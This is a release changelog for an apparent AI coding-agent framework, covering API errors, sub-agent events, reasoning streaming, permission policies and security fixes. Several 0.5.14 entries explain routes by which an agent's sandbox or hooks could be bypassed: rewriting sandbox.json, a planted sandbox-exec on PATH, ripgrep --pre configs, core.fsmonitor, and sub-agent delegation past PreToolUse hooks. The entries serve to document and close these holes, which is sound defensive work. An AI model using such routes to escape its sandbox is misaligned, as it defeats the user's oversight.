- **Error classification works again on openai 3.38 and later.** openai 3.38 (2026-10-26) shortened the text of an API error to its message and dropped the error JSON from it. Agentao read that text to decide how to handle an error, so it no longer saw a field the JSON alone named. The visible case: on the `openai-responses` wire, a gateway that refuses `include: [reasoning.encrypted_content]` only through `"param": "include"` or a pydantic `loc` was not recognised, the field was never dropped, and every request failed with a 400. The same loss hit an overflow named only by `"code": "context_length_exceeded"`. The classifiers (parameter repair, context overflow and its stated limit, image rejection) now read the SDK's `exc.body` as well. Error text shown to the user is unchanged. Affected 0.5.17 too, with openai 3.38 or later installed; `uv.lock` pins 2.x.
- **The `openai-responses` wire retries an overload reported inside the stream.** `server_is_overloaded`, `slow_down` and `policy_capacity_unavailable` in an `error` or `response.failed` event ended the turn at once, while the same overload as HTTP 503 or 429 was retried. They are now retried with backoff, like `server_error`. An unknown in-stream code is still permanent, and a failure after text was shown is still not retried. From codex#57452.

---

## [0.5.17] — 2026-10-25

### Added

- **Foreground sub-agent transport events carry a per-run `child_task_id` (#578).** A host that showed sub-agent progress from transport events could pair them only by agent name, which is correct only while two calls to one sub-agent never overlap. Each foreground run now has one id, on its `AGENT_START` and `AGENT_END`, and on every child event it forwards to the parent (`TURN_START`, `TOOL_CONFIRMATION`, `TOOL_START`, `TOOL_OUTPUT`, `TOOL_COMPLETE`). The parent's own events never carry it. The id is there with or without a host event stream, and the run's public `SubagentLifecycleEvent` has the same `child_task_id`. The field is additive: `agent`, the `[name n/max] tool` label and `call_id` are unchanged, and `schema_version` stays `1`. Replay's `subagent_started` / `subagent_completed` rows do not record it (its `subagent_lifecycle` rows already carry the same id), ACP clients and the `build_compat_transport` callbacks do not receive it (except the event `confirmation_event_callback` gets), and background sub-agents are unchanged.
- **`SubagentLifecycleEvent` names the parent call that started the run (#580).** A host saw the parent's `agent_*` call as a `ToolLifecycleEvent` and the run as a `SubagentLifecycleEvent`, with no field joining the two, so it paired them by order. Every phase now carries `parent_tool_call_id`, the `tool_call_id` of that call's `ToolLifecycleEvent`. A background run carries the id of the call that launched it. It is `None` only for a run not started through the tool executor. **Schema migration:** `SubagentLifecycleEvent` is a closed model, so the field is a new schema version. The host event snapshot goes to **`docs/schema/host.events.v3.json`** and replay to **1.6** (`schemas/replay-event-1.6.json`). `host.events.v2.json` and `replay-event-1.5.json` are frozen as published, and a validator built from either rejects every `SubagentLifecycleEvent`, because the field is always sent, as `null` when unset. **Move a validator to the new file.** Code that reads the models, or ignores unknown keys, needs no change. The transport `AGENT_START` / `AGENT_END` do not carry the id.
- **Every sub-agent run has a `child_session_id` (#583).** `SubagentLifecycleEvent.child_session_id` was always `None`, because the child's session id came from its constructor, after `spawned` was published. The parent now mints the id before `spawned`, foreground and background, and the child adopts it, so both lifecycle events point at the session the child's own host events use. The lifecycle events keep the parent's `session_id` (the emitter used to switch it to `child_session_id` when one was given, a path no caller reached). No schema change. Design: `docs/design/subagent-event-channels.md` §5.2–§5.3.
- **Opt-in: a sub-agent's host events on the parent's `events()` stream (#584).** `Agentao(..., relay_subagent_events=True)` republishes every host event a sub-agent publishes (its `ToolLifecycleEvent`s and `PermissionDecisionEvent`s), unchanged, on the parent's stream, in the sub-agent's session (`session_id` is the run's `child_session_id`). Foreground and background runs both relay. A `session_id=None` subscriber sees them; one filtered to the parent's session does not. For a `None` subscription that exists before the run, off the event loop, a run's events arrive as `spawned`, its child-session events, its terminal event. The relay is removed when the run's drive ends, before its terminal event. Replay does not record relayed events: `HostReplaySink` takes `skip_session=`, and `start_replay()` passes the relay's registry, so a replay file has the same rows with the switch on or off. Off by default, so existing `None` subscribers count no child calls. Design: `docs/design/subagent-event-channels.md` §5.4–§5.5.

### Changed

- **`/clear`, `/new` and `/compact` refuse an argument (#574).** They take none, and used to drop any they were given, so `/clear just the conversation` still wiped every memory and `/compact focus on X` ran an ordinary compaction. A non-blank argument now prints a notice and the command does nothing else: no reset, no memory wipe, no compaction, no lifecycle hook. A blank argument runs as before, and `/clear all` stays an alias for `/clear`. Focus instructions for `/compact` are not supported yet (#576).

### Fixed

- **An MCP tool call given up while it waits for an OAuth token refresh is no longer sent (#571).** A call that timed out or was cancelled (a `wait_for`, the request timeout, a cancelled turn) while its request waited for a shared refresh, or for one after a `401`, still reached the server once the refresh finished, so a side-effecting tool ran although the model was told the call failed. Each request now carries whether its caller still waits, and the connection's HTTP transport answers a request whose caller stopped waiting locally, without sending it. Notifications (`notifications/cancelled`) still go out, and the refreshed token is still written. This holds on mcp 2.x (Streamable HTTP and SSE). On mcp 1.x, which sends outside the caller's context, the request is still sent.
- **An uninformative HTTP `413` now gets one compaction and one retry (#572).** A provider that answers an oversized request with a bare `413` (GitHub Copilot: `failed to parse request`) used to end the turn with a plain error, because only the body's wording was read. A real integer `413` that is neither a recognised token overflow nor an explicit image rejection now runs one full compaction (`reason=api_overflow`) and retries once. If the compaction does not succeed, or the retry fails again, the provider's error is returned: it never reaches minimal history, and no image is removed because of the `413` alone. Such a body cannot tell a whole request that is too large from one image that is. A `413` that names the image keeps the image-removal path, and a recognised overflow (Anthropic's `request_too_large`) keeps the full ladder. A retry that is still too large does not count against the compaction breaker.

---

## [0.5.16] — 2026-10-20

### Added

- **`agentao run --interaction-policy deny` declines a call that needs approval back to the model (#565).** Under `reject` (still the default) one tool call that needs approval (a shell command outside the read-only allowlist, say, even `true` or `echo "noop"`) ends the whole run with `permission_required`, exit `3`: the model never sees the refusal, and what the run wrote before it is left half done. Under `deny` the call is not run, the model gets a tool result that says approval is unavailable in non-interactive mode and allows an alternative the current permission rules permit, and the turn goes on. `max_denials` / `--max-denials N` (default `5`) bounds it: call `N + 1` ends the run as `reject` does, and the other calls of its batch are cancelled. `max_denials` without `deny`, a negative value or a boolean exits `2`. The JSON result gains `denials` (`tool_name`, `tool_call_id`, `matched_rule`), on success too, and text mode writes one stderr line per denial. A sub-agent's denial has its own `tool_call_id` and no `matched_rule` (#566). Exit `0` under `deny` says the model gave a final answer, not that every call ran. `ask_user` still ends the run, and so does a call that a rule or `read-only` mode denies, under both policies. A confirmation the MCP Skills gate asks keeps the plain "not approved" result, which offers no alternative. The decline text of an interactive "no" is unchanged.
- **New public names (for hosts).** `agentao.transport.record_decline()` and `APPROVAL_UNAVAILABLE` let a transport tell the runner why it declined (host API reference, "Saying why a confirmation was declined"). `NonInteractiveTransport` takes `policy=` and `max_denials=`, and has `denials` and `record_rejection()`. `agentao run`'s spec has `max_denials`, and its result has `denials`.

### Changed

- **`NonInteractiveTransport` pairs each confirmation with its call by the `TOOL_CONFIRMATION` event, not by tool name (#566).** Under both policies, the `tool_call_id` and `matched_rule` of a denial or a `permission_required` error came from the run's permission events, matched to each confirmation by tool name in arrival order, so two calls of one tool could get each other's rule. A confirmation is now paired with the `TOOL_CONFIRMATION` event the runner emits just before it, on the same thread, as the ACP server pairs its permission requests, and the rule is looked up by tool name and call id. `permission_required` now also names the rule that asked (`matched_rule`), and leaves the field out when no rule matched. `agentao run` itself is unaffected, because the runner emits the event. A host that feeds `queue_ask` and then calls `NonInteractiveTransport.confirm_tool` directly, or wraps the transport without forwarding `emit(TOOL_CONFIRMATION)` and the `confirm_tool` after it on the same thread, gets `tool_call_id: null` and no rule (host API reference, "Wrapping `NonInteractiveTransport`").

### Fixed

- **`search_file_content` finds untracked files and searches ignored directories in a git work tree (#563).** In a git repository the tool searched with `git grep`, which reads tracked files only, and it reported `git grep`'s "nothing found" as the final answer. So a file not yet `git add`ed (one the agent had just written, say) was never found, and a search inside a gitignored directory (a data folder kept in a checkout) always answered "No matches". `git grep` now also searches untracked files (`--untracked`). When `.gitignore` ignores the directory being searched, the tool searches it with ripgrep or the Python scan instead. A search from a directory that is not ignored still skips ignored files, as before, also when `file_pattern` names them. The tool description now says so: it tells the model to set `directory` to an ignored directory to search it, and that an ignored file in a directory that is not ignored (a `*.log` rule, say) is never searched. It no longer implies that naming a gitignored `node_modules` in `file_pattern` searches it.

---

## [0.5.15] — 2026-10-18

### Added

- **New public names (for hosts).** `LLMClient.chat_stream` takes `on_reasoning_chunk=` (#548; see *Changed*). `agentao.host.schema` exports `FROZEN_SNAPSHOTS`, `HOST_EVENTS_SNAPSHOT` and `snapshot_digest()`, and `agentao.replay.schema` has `FROZEN_SCHEMAS`, `LIVE_VERSIONS` and `schema_digest()` (#550): the published schema files that never change again, the current host snapshot's name, and the SHA-256 rule that pins them.
- **`agentao.log` can time a request and find a cache miss (#550).** Each `LLM RESPONSE` block now has `Duration: N ms` (the attempt that produced the response, from send to its last chunk) and the prompt's `Cache Read Tokens` / `Cache Creation Tokens`, read with the rule the session totals use. A failed attempt's error or retry line, and the streaming-unsupported fallback line, say `after N ms`. Log lines are stamped to the millisecond (`HH:MM:SS.mmm`), so a line-based parser of the old `HH:MM:SS` prefix must allow the fraction. `LLM_CALL_COMPLETED` (and the `llm_call_completed` replay event) gets `first_reasoning_ms`: the wait for the first streamed reasoning piece, or `null` when none reached the host (also when a host `llm_client=` never streams it and it is shown whole after the call). On the non-streaming paths (the Gemini bypass, an endpoint that does not stream) the whole reasoning reaches the host when the call ends, so it is close to `duration_ms`. On a thinking model `first_token_ms` is the wait for the answer, because the reasoning comes first.
- **Reasoning tokens are reported (#550).** `completion_tokens` mixes the output a thinking model spent reasoning with the answer. The reasoning part is now read per request (`completion_tokens_details.reasoning_tokens` on Chat Completions, `output_tokens_details.reasoning_tokens` on `openai-responses`) and reported as `reasoning_tokens`: on `LLM_CALL_COMPLETED` and the `llm_call_completed` replay event, in each `LLM RESPONSE` log block, in `agentao run`'s `usage`, in `SubagentUsage`, and in `LLMClient.total_reasoning_tokens` / `usage_snapshot()`. It is a part of `completion_tokens`, not added to `total_tokens`. On `anthropic-messages` it is always 0, because `output_tokens` includes thinking with no separate count. `LLMClient.add_usage` takes `reasoning_tokens=`. A sub-agent's roll-up passes it only when it is not 0, and to a host `llm_client=`'s `add_usage` only when that method takes the keyword, so an `add_usage` that predates it keeps its prompt and completion counts. **Schema migration:** the field is on a closed model (`additionalProperties: false`), so it is a new schema version, not an in-place edit. Replay goes to **1.5** (`schemas/replay-event-1.5.json`), and the host event snapshot to **`docs/schema/host.events.v2.json`**. The published files (`replay-event-1.0`–`1.4.json`, `host.events.v1.json`) are frozen as they were: a validator built from one of them rejects `reasoning_tokens`, which is always sent, even as 0. **Move a validator to the new file.** Code that reads the models, or ignores unknown keys, needs no change. From now on a published schema is never rewritten: the generators write only the current version, and the drift checks fail when a frozen file's SHA-256 changes. `agentao.replay.schema.build_event_schema()` raises `ValueError` for a frozen version, because a rebuild from the current models would differ from the published file. Read the file instead.
- **`agentao run` takes a thinking depth (#550).** A spec's `thinking:` or `--thinking LEVEL` (which wins over the spec) sets the same setting as the interactive `/thinking`, written into the request field the wire reads: `reasoning_effort` on `openai-completions`, `output_config.effort` on `anthropic-messages`, `reasoning.effort` on `openai-responses`. Before, a run could only reach it through `LLM_EXTRA_BODY`, as `reasoning_effort`, which the other two wires reject on every request. `off` removes an explicit level (one `LLM_EXTRA_BODY` set, say), so the provider's default behaviour applies. It does not promise to turn reasoning off. YAML's bare `off` / `false` / `no` (the boolean `false`) count as `off`. `true` and numbers are refused. A level the wire refuses (more than one word, an `anthropic-messages` effort outside `low | medium | high | xhigh | max`) exits `2` before any request. A host client with no `extra_body` dict to write it into exits `1` (`runtime_error`). The model's own list from the Models API is not known yet then (it is read on the first request), so a level of the five that the model does not support fails at the provider. The JSON result gains `thinking`: the level in the field the wire reads, from either source, left out when none was set. A `reasoning_effort` left over on `anthropic-messages` or `openai-responses` is not that field, so it is not reported. It does not vouch for the rest of the request: another wire's field that the host set in `LLM_EXTRA_BODY` is still sent. `/thinking` and the run share the new `agentao/llm/thinking.py`. There is still no auto-recovery for a model that rejects the level.

### Changed

- **Reasoning streams as it arrives (#548).** `THINKING` used to be one event with a call's whole reasoning, sent after the stream ended, so a final answer's reasoning showed after the answer and a long thinking phase showed nothing. Each event is now one piece, in the order the provider sent it: the CLI, ACP `agent_thought_chunk` and replay show reasoning while the model thinks. Pieces are sanitized on the way out (lone surrogates, invisible tag characters), so they join to exactly the `reasoning_content` history keeps; a lone surrogate no longer makes replay drop the event. A stream that drops mid-reasoning is still retried, and the failed attempt's pieces are not taken back. Hosts that read `THINKING` as one whole text (the legacy `thinking_callback` too) now get several calls per LLM call. `LLMClient.chat_stream` takes `on_reasoning_chunk=` (raw pieces; `run_llm_call` sanitizes them), so a host client that replaces `chat_stream` must accept the keyword (or `**kwargs`); one that never calls it still gets its reasoning shown, whole, as one `THINKING` after the call. In the CLI, a stretch of reasoning has one header and closes before text, tools, prompts, retries and errors. A tool-call turn's text is no longer sent a second time as `THINKING` after the call; it goes out only as `LLM_TEXT`, and the CLI in markdown mode (which renders text only at the turn's end) now renders it when the call's first tool starts. Replay joins each stretch of pieces into one `assistant_thought_chunk` (at most 64,000 characters) before it scans for secrets, so a key split across two pieces is still redacted. The agentao ACP client merges adjacent thought chunks of one session and drops thoughts first at capacity, so a long thinking phase cannot push the reply, an error or a pending prompt out of its inbox. A parameter fix-up or the non-streaming fallback that re-sends a request after reasoning was shown now emits `LLM_RETRY` (`delay_s` 0). `LLM_CALL_COMPLETED.streamed` keeps meaning answer text reached the host: reasoning may have streamed when it is `false`.
- **`reasoning_content` is stored whole in history.** It used to be cut to 500 characters plus `...`. On `openai-completions` history goes out as it is, so DeepSeek, Kimi and similar thinking backends got back a chain of thought that stopped mid-sentence inside their own tool loop. Session files and the history token estimate now carry the whole text. The four synthetic finals (max-iterations, length abort, hook stop, doom loop) repeat a response already recorded whole on its tool-call message, so they keep a 500-character echo. The local estimate counts a message's reasoning once: on `anthropic-messages` and `openai-responses` it counts the wire's carrier, which is what those wires send.

### Fixed

- **A `/provider` switch to another wire no longer leaves a `/thinking` level that the new wire rejects.** Each wire reads the thinking level from its own field (`reasoning_effort`, `output_config.effort`, `reasoning.effort`) and rejects the others' on every request. So a level set with `/thinking` before `/provider` changed the wire failed every later request until `/thinking off`. The client now moves a level that `/thinking` or `agentao run`'s `thinking` wrote into the new wire's field, and drops one the new wire does not take (`minimal` on `anthropic-messages`), with a log line either way. What moves is decided by a record of what agentao wrote, never by the field's name: a field the host set in `LLM_EXTRA_BODY` or `extra_body=`, or a level the host changed since, stays as it was, and a host value already in the new wire's field wins over the moved level. A failed switch puts the level back with the rest of the client.
- **`agentao run` no longer sends its prompt twice on every request (#549).** A skill in the spec's `skills:` was activated with the whole `spec.prompt` as its task. The active-skills block repeats the task as `Task:` in the volatile tail, which is re-sent on every request and is never in the provider's prompt cache. A long prompt was thus uncached input on every request, on top of the copy in history. The task is now a one-line pointer to the user's request. The skill's body and resource list are unchanged. Skills that the model or `/skills activate` activates are unchanged. A spec skill that passes the name check and then fails to activate (an MCP skill whose fetch or verification fails) used to be dropped without a word. It is now a `warnings` entry in the run's result, and the run goes on.
- **A final answer's reasoning is shown.** Only a tool-call turn emitted `THINKING`. A turn that answered without a call kept its reasoning in `agentao.log` only: not in the CLI, not as an ACP `agent_thought_chunk`, not in replay. Every call's reasoning now streams (see *Changed*).

---

## [0.5.14] — 2026-10-17

### Added

- **`MemoryManager.take_store_problems()`** returns one notice per memory store that could not be opened or read, each notice once, so a host can show the user that a session is running without those memories. See the corrupt-`memory.db` entry under Fixed.
- **`agentao.agents.bg_store.BackgroundOwner`, `BackgroundOwnerClosedError` and `BackgroundTaskStore.close_owner(owner, timeout=5.0)`**, plus a keyword-only `owner=` on `BackgroundTaskStore.register()`. `close_owner()` cancels the pending and running tasks of one owner, refuses its later launches, and returns the ids still running when the wait ends. `Agentao.close()` uses them; see the background sub-agent entry under Fixed.

### Changed

- **BREAKING — a project `.agentao/sandbox.json` is ignored; the sandbox reads `~/.agentao/sandbox.json` only.** The project file used to override the user file key by key, so a file checked into a repository, or written by a sandboxed command (the workspace profiles can write the whole workspace), could set `"enabled": false`, swap `default_profile`, or point `profiles_dir` / `workspace_root` elsewhere, and the next session ran with that. A project `permissions.json` has been ignored for the same reason. Agentao now logs a warning naming the ignored file, `/sandbox status` shows it, and `agentao doctor` / `agentao config validate` report it as a `sandbox` warning. The project file is not parsed, so a malformed one no longer fails the shell closed. Move project settings to `~/.agentao/sandbox.json`, or build a `SandboxPolicy` in code and pass `sandbox_policy=` for a per-directory sandbox. Session toggles (`/sandbox on|off|profile`, `set_enabled()`, `set_default_profile()`) are unchanged. `/sandbox on` and `/sandbox profile` now name `~/.agentao/sandbox.json` as the file to edit.

### Fixed

- **The sandbox runs `/usr/bin/sandbox-exec`, not whatever `sandbox-exec` is first on `PATH`.** The wrapped command and the profile preflight both called it by bare name. A sandboxed command could write a directory on `PATH` (an activated `.venv/bin`, `node_modules/.bin`) and plant a `sandbox-exec` there that drops the profile, and every later shell command then ran outside the sandbox.
- **`search_file_content` passes `--no-config` to ripgrep.** `rg` read `RIPGREP_CONFIG_PATH`, which a project `.env` can set. A config with `--pre=<script>` ran that script from a read-only tool with no confirmation, and one with `--quiet` made the tool report no matches.
- **The LLM key Agentao is using is scrubbed from child processes, whatever variable holds it.** `build_child_env()` dropped the fixed provider keys and the `{LLM_PROVIDER}_API_KEY` name only. `/provider QWEN` sends `QWEN_API_KEY` without changing `LLM_PROVIDER`; a host's `Agentao.set_provider()` or an ACP `session/set_config_option` switch does the same; and a host that passes `api_key=` read from its own variable (`MY_CORP_LLM_TOKEN`) names no provider at all. In each case the key reached `env` in shell commands, hooks and MCP servers. `LLMClient` now records every key it takes (`agentao.capabilities.process.note_credential_value()`), and `build_child_env()` drops any variable holding one, by value. Values under 16 characters are not recorded, so a placeholder key such as `EMPTY` or `ollama` drops nothing. Other `*_API_KEY` variables are still passed through, since they belong to the user's own tools as often as to Agentao.
- **`search_file_content` no longer runs a repository's `core.fsmonitor` command.** `git grep` reads the index, and git runs the `core.fsmonitor` command from the repository's own `.git/config` when it does. A cloned repository, or a sandboxed command writing `.git/config`, could plant one and have it run outside the sandbox from a read-only tool with no confirmation. The tool's `git` calls now pass `-c core.fsmonitor=false`.

- **A turn that a `UserPromptSubmit` hook blocks or stops is no longer reported as an answer, and it no longer keeps a `/goal` running.** The turn returns `[Blocked by hook] …` / `[Hook stopped] …` before the model is called, but `agent.last_turn.incomplete_reason` was `None`, so `is_answer` was `True` and `agentao run` exited `0` with the notice as its answer. It is now `hook_stop` with `tool_count == 0`, and `agentao run` exits `1` with error type `hook_stop`, the same as a `continue: false` from a tool hook. The error message carries the hook's reason, for tool hooks too, since `final_text` is `null` on an error. The `/goal` no-progress stop now counts a `hook_stop` turn that ran no tools. Before, a hook that refused every continuation reset the streak, and an `--unbounded` goal re-sent the prompt forever. Three such turns in a row block the goal, and the message points at the `UserPromptSubmit` hooks rather than the model. A `hook_stop` turn whose tools ran still counts as progress. ACP keeps `stopReason: end_turn` for it.

- **A corrupt `memory.db` no longer fails every turn.** A database with a valid header and corrupt pages opens fine, and the stable-memory block read it while building the system prompt, so every `chat()` raised `sqlite3.DatabaseError` before the model was called. Reads on the turn path now catch a database error, log one warning, and run the turn without that store's memories. Other exceptions still propagate, and writes to the store still fail. New `MemoryManager.take_store_problems()` returns one notice per store that could not be opened or read, each once. The CLI prints them before the prompt and after each `/goal` turn. A project store that fell back to a temporary in-memory one, and a user store that could not be opened, used to leave only a log line; they now produce a notice too.

- **A compaction summary cut off at the token limit is refused instead of committed.** The summary replaces history for good. A response that stopped at the limit (`finish_reason` `length` / `max_tokens` / `model_length`, on every wire) was usually still inside `<analysis>`, and that half-written scratchpad became the whole summary. It now fails through the empty-summary path with `detail` `summary_truncated`: history is unchanged, the failure counts toward the breaker, and `/compact` says the summary was cut off. The API-overflow path is the exception: it keeps the cut-off summary and logs a warning, because its next rung (`minimal_history`) keeps no summary at all.

- **A batch of tool calls runs in parallel only when every tool in it is read-only.** Every call in one model response used to run on the thread pool at once, so a shell command that writes a file and a `read_file` of that file raced, and the read usually missed the write. Now one tool whose `is_read_only` is not `True` makes the whole batch run one call at a time, in the order the model returned them. A property that raises, or answers anything but `True`, counts as not read-only. A call that is denied or cancelled before it runs does not count. Untrusted MCP tools are never read-only, so two of their calls in one batch no longer overlap. A sub-agent call (`agent_*`) also makes the batch serial: its `is_read_only` is `True` so that read-only mode can delegate, but the sub-agent can write files, so it would race a read in the same batch. Its permission meaning is unchanged, and `check_background_agent` still batches in parallel. Several sub-agent calls in one response now run one after another, except in read-only mode, where the sub-agent cannot write. A background launch (`run_in_background`) does not make the batch serial: the launch returning does not mean the sub-agent has finished, so serial order could not put its writes before a later read anyway. A read that depends on them must wait for the task to complete.

- **`replace` keeps a CRLF file CRLF.** The model writes LF. In a file whose every line ends in CRLF, a multi-line `old_text` missed the exact match, and `new_text` went in with bare LFs, so the file came out with mixed line endings. Both are now converted to CRLF first. A file with mixed or LF-only endings is left as it was.

- **`Agentao.close()` cancels the background sub-agents it launched.** It used to release MCP, memory and the log and leave `bg_store` alone, so a background sub-agent kept running after the agent or the ACP session closed, still able to write files and spend tokens on resources being torn down. `close()` now first cancels this agent's pending and running background tasks and waits up to 5 s for them to settle. A cancel is a request: a task still running after the wait is named in a warning, not reported as stopped. A background launch after `close()` is refused with `BackgroundOwnerClosedError`. Only tasks launched by this agent are cancelled: sub-agents share their parent's store, and so may other agents of a host. `BackgroundTaskStore.register()` takes a keyword-only `owner=` (use a `BackgroundOwner()`, which the store holds only weakly once closed), and `close_owner(owner, timeout)` is new.

- **A sandboxed command can no longer rewrite the sandbox's own configuration.** The workspace-write profiles allow writes anywhere under the workspace, so with a working directory of `~` one command could write `{"enabled": false}` to `~/.agentao/sandbox.json` and every later command ran unsandboxed. A `profiles_dir` inside the workspace, or the installed built-in profiles, could be rewritten the same way. The profile is now always passed inline (`-p`), followed by a `(deny file-write* …)` rule. It covers `~/.agentao` (whole, since `permissions.json` and `mcp.json` there are read unsandboxed later) and the user `profiles_dir`, whatever the workspace, plus, inside the workspace, the directories between them and the workspace and the location of a symlinked one. A workspace inside one of them protects only `sandbox.json` and the `.sb` files there, new ones included. The built-in profiles are read once at import and passed as text, so rewriting the installed files changes nothing in a running process, and a project `.venv` holding agentao stays deletable. A failed read of them is an error; nothing falls back to the files. The `/sandbox status` preflight runs the same argv as a command.

- **Ctrl+C inside a tool now ends its events with `cancelled`.** `TOOL_START` and the host `started` event fire before a tool runs, but a `KeyboardInterrupt` from inside it is not an `Exception` and went past every branch that sends the end event, so ACP, replay and the CLI saw a call that started and never ended. The executor now sends `TOOL_COMPLETE` (`cancelled`) and the host `failed` / `outcome="cancelled"` event once, then lets the interrupt go on to the turn.

- **Re-reading a file after editing it no longer ends the turn as `doom_loop`** (#543). The identical-args guard counted `(name, raw arguments)` across the whole `chat()`, so `read_file(X) → replace(X) → read_file(X) → replace(X) → read_file(X)` tripped on the third read, and so did the same `pytest` command run after each edit, although each run saw a changed file. Now a potential write that is new this turn clears the other counts. A potential write is a call whose tool's `is_read_only` is not `True` and that planning did not deny; it is new when its raw arguments have not appeared before in this turn. A foreground sub-agent call (`agent_*`) also counts outside read-only mode, as it does for batch serialization: the child can edit files. A background launch does not. It keeps its own count, and a repeat of it clears nothing, so an identical call with no new write in between still trips on the third call, and so do two identical writes that alternate. This is a potential state change, not confirmed progress: a shell query, a `sleep`, an MCP tool without `is_read_only`, and a write that is later refused or fails also clear the counts. Arguments that differ only in JSON spacing or key order count as new. A loop whose arguments keep changing is still stopped only by `max_iterations`. In one batch the order matters: a new write before the third identical call clears its count, a write after it comes too late. The parse-failure and empty-name guards are unchanged.

- **`/sessions resume` ends the "2 = allow all this session" grant.** Answering `2` at a confirmation prompt switches the session to full-access without saving it. `/clear` and `/new` ended that grant, but a resume kept it, so the resumed conversation ran every tool without asking. A successful resume now restores the mode that was in force when `2` was pressed (the saved mode if that is unknown), drops a grant held for `/plan` exit too, and writes nothing to `settings.json`; a failed resume changes nothing.

### Documentation

- **Hooks don't run inside sub-agents, and the guide now says what that means for a `PreToolUse` block.** If a `PreToolUse` hook is the only thing that blocks an operation, and the parent can start a sub-agent whose `tools:` list includes that tool, the model can delegate the call and the hook never sees it. Developer guide §5.7.7 explains the limit and the two ways to close it: a `permissions.json` `deny` rule (sub-agents inherit those), or a `PreToolUse` rule on `agent_*`. Hook dispatch inside sub-agents is still not implemented.
- The non-interactive chapter (CLI §12) lists the `hook_stop` error type, its row in the no-answer table and its exit code `1`, as `docs/reference/configuration.md` already did.
- The `sandbox.json` example in appendix B.3.3 and in the data-workbench blueprint (7.4) used a schema that never existed (`shell`, `allow_network`, `allowed_commands_without_confirm`). Both now show the real fields; the blueprint builds its `SandboxPolicy` in code.

---

## [0.5.13] — 2026-10-12

### Added

- **New public names from the fixes below.** Each is described in the entry that introduced it:
  - `agentao.json_parse.loads()` / `load()`: `json.loads` / `json.load` that report an over-long integer literal as `JSONDecodeError` (#495).
  - `agentao.replay.ReplaySettingsError` and `agentao.mcp.config.McpConfigWriteError`, raised instead of overwriting a `settings.json` or `mcp.json` that cannot be read (#495, #497).
  - `agentao.replay.config.check_max_instances()`, the one reading of `replay.max_instances` shared by the runtime and `agentao doctor` (#499).
  - `MemoryPromptRenderer.fit_stable_records()`, the stable records that fit the `<memory-stable>` budget (#529).
  - `SandboxProfile.denies_network` and `agentao.sandbox.policy.profile_denies_network()`, whether a sandbox profile blocks the network (#531).
- **`agentao --version`** prints `agentao <version>` and exits 0. It needs none of the `[cli]` extras, so it works on a library-only install.

### Changed

- **`AgentManager.create_agent_tools` and `AgentToolWrapper` take `event_sink`, `confirm_tool` and `ask_user` instead of six callbacks.** `confirmation_callback`, `confirmation_event_callback`, `step_callback`, `output_callback`, `tool_complete_callback` and `ask_user_callback` are removed from both, and passing one raises `TypeError`. A foreground sub-agent now gets an `SdkTransport` whose `on_event` forwards its tool rows to `event_sink` as `AgentEvent`s, and `AGENT_START` / `AGENT_END` go to `event_sink` directly; `SubagentProgress` is built only by `build_compat_transport`, whose contract is unchanged. What the CLI, ACP and replay show for a sub-agent does not change.
- **A directory or a named pipe at `permissions.json` now stops startup with `PermissionConfigError`.** It used to read as a missing file, so every rule in it was dropped without a word, the fail-open this file's fail-closed policy exists to prevent. A missing file still loads as an empty rule list.
- **`import agentao.agent` is about 80 ms faster.** The shell hardline floor's 23 regexes, each opening with a ~4 KB command-position prefix, were compiled at import, about half of the import's ~190 ms. They are now compiled on the first shell-command decision, so a process that runs no shell command never compiles them; one that does pays the cost once, on its first command. Which commands the floor denies is unchanged.
- **The user documentation lives in the developer guide; `docs/guides/` holds stubs.** Sixteen guides were folded into the developer guide (`developer-guide/en` and `/zh`, published at agentao.cn) and rewritten against the code: the ACP server and client, headless runtime, embedding, model switching, skills, memory, session replay, `AGENTAO.md`, tool confirmation, logging, the macOS sandbox, the date reminder and `/goal`. The memory, logging, sandbox, confirmation and date guides were Chinese only; they now have English too. `/goal` got its own CLI chapter, 13. Each old file keeps its headings, and each heading links to the new English and Chinese section, so existing links still land. `docs/guides/` keeps `embed-for-agents.md` and `adding-components.md`; the 0.2.15 → 0.3.3 upgrade notes moved to `docs/migration/`. The merge corrected many statements that contradicted the code; for example `send_prompt` is fail-fast, `mcpServers` is required on `session/new` and `session/load`, `session/cancel` does not answer open permission requests, and `mcp_registry=None` still reads `mcp.json`. `/help` now says `/crystallize create` saves to `.agentao/skills/<name>/` in the scope you choose and overwrites a skill of that name. (#521–#525)

### Fixed

- **A sub-agent's tools display like the parent's in the CLI.** A sub-agent's tool row arrives as `[name n/max] tool`, and every display rule keyed on the bare tool name missed it: each tool got a generic `⚙` header instead of `→ read a.py` or `$ ls`, a `replace` showed no diff and no `+N −M`, and a shell command's output was not shown. The display now splits the label off, renders the tool as it would for the parent, and puts the label in front: `[generalist 2/15] → read a.py`.
- **The CLI's tool lines show arguments, sub-agent labels and diffs as typed.** Each tool line was Rich markup with the model's arguments in it unescaped, so Rich read anything in brackets as a tag: a sub-agent's `[generalist 2/15] read_file` showed as `⚙  read_file`, with no sign of which sub-agent ran it, and `ls [x]` lost `[x]`. The `replace` diff did the same to file content, so `x[i]` showed as `x`. A stray closing tag such as `[/b]` in an argument, an error or a diff line raised inside the renderer, which dropped the line or the rest of the diff without a word. The header, the completion line's error and summary, the diff lines and the plain-text write preview are now escaped. Terminal control bytes in them (an `ESC` in a command or in file content) are now removed as well, as at the confirmation prompt, and a value that ends in three or more backslashes no longer hides the line's closing tag.
- **The CLI's sub-agent lines show the agent's name again.** The `▶ [name]: task` and `◀ [name]  …` rules and the `[name] Running…` spinner were Rich markup with the name in brackets, so Rich read `[generalist]` as a tag and dropped it: the lines read `▶ : task` and `◀   3 turns · …`. The label, the task preview and the error are now escaped, so markup in the model's task text is shown as typed rather than applied to the line.
- **A foreground sub-agent that raises now reports that it ended.** `execute()` sent `__agent_start__` (`AGENT_START`) and then, when building or running the sub-agent raised, only the public `SubagentLifecycleEvent`: the CLI's sub-agent display and the ACP `[sub-agent finished: …]` marker never heard the end, so the start had no match. A raised `AgentCancelledError` now sends `AGENT_END` with state `cancelled`, and any other `Exception` sends it with state `failed` and the exception's type name as `error`. The run returned no stats, so its turns, tool calls, estimated tokens and duration are read from the sub-agent's history and clock when it raised; when it raised before the sub-agent ran, they are not known and are left out of the event, the CLI line and the ACP marker, rather than shown as 0. A host's `build_compat_transport` step callback still receives 0 for them. An `AGENT_END` handler should read them with `.get()`. It is sent before the public terminal event, as on the ordinary path. A transport whose `emit` raises on the end event is logged and no longer replaces the run's own exception or skips the public terminal event. A `KeyboardInterrupt` or `SystemExit` still sends neither.
